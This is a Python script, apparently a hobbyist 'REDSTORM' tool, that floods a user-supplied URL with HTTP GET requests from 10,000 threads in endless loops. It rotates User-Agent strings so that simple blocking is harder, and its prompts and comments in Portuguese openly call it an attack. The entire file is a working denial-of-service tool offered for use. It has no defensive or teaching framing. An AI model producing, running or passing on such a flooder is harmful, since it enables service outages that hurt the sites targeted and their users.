import threading
import requests
import random
import sys
import time

VERMELHO = "\033[31m"
VERDE = "\033[92m"
AMARELO = "\033[33m"
ROJO = "\033[91m"
RESET = "\033[0m"


progress_chars = [
    "=" * i + " " * (20 - i) 
    for i in range(21)
]

for i, progress in enumerate(progress_chars):
    porcento = int((i + 1) / len(progress_chars) * 100)
    sys.stdout.write(
        "\r" + VERMELHO + progress + f" {porcento}%"
    )
    sys.stdout.flush()
    time.sleep(0.1)

print(RESET)

#menu


print(ROJO + """╔══════════════════════════════╗
║          REDSTORM            ║
║       CYBER WANDERER         ║
╚══════════════════════════════╝""" + RESET)
print(ROJO + "GitHub: https://github.com/kennedy-0" + RESET)
# Configurações do Alvo
TARGET_URL = str(input(ROJO + "Digite a URL do alvo: " + RESET))

THREADS_COUNT = 10000               # Quantidade de threads simultâneas
REQUEST_COUNT = 1000000             # Requisições por thread

# Lista de User-Agents para evitar bloqueios simples por assinatura de navegador
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0"
]

def attack():
    """Função que executa o loop de requisições"""
    while True:
        try:
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Cache-Control': 'no-cache',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive'
            }
            response = requests.get(TARGET_URL, headers=headers, timeout=5)
        except requests.exceptions.RequestException:
            pass

def start_attack():
    print(f"Iniciando ataque em: {TARGET_URL}")
    print(f"Lançando {THREADS_COUNT} threads...")
    
    threads = []
    
    for i in range(THREADS_COUNT):
        t = threading.Thread(target=attack)
        t.daemon = True 
        threads.append(t)
        t.start()
        
    print("Ataque em execução. Pressione Ctrl+C para parar.")
    
    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("\nAtaque interrompido pelo usuário.")
        sys.exit()

if __name__ == "__main__":
    start_attack()
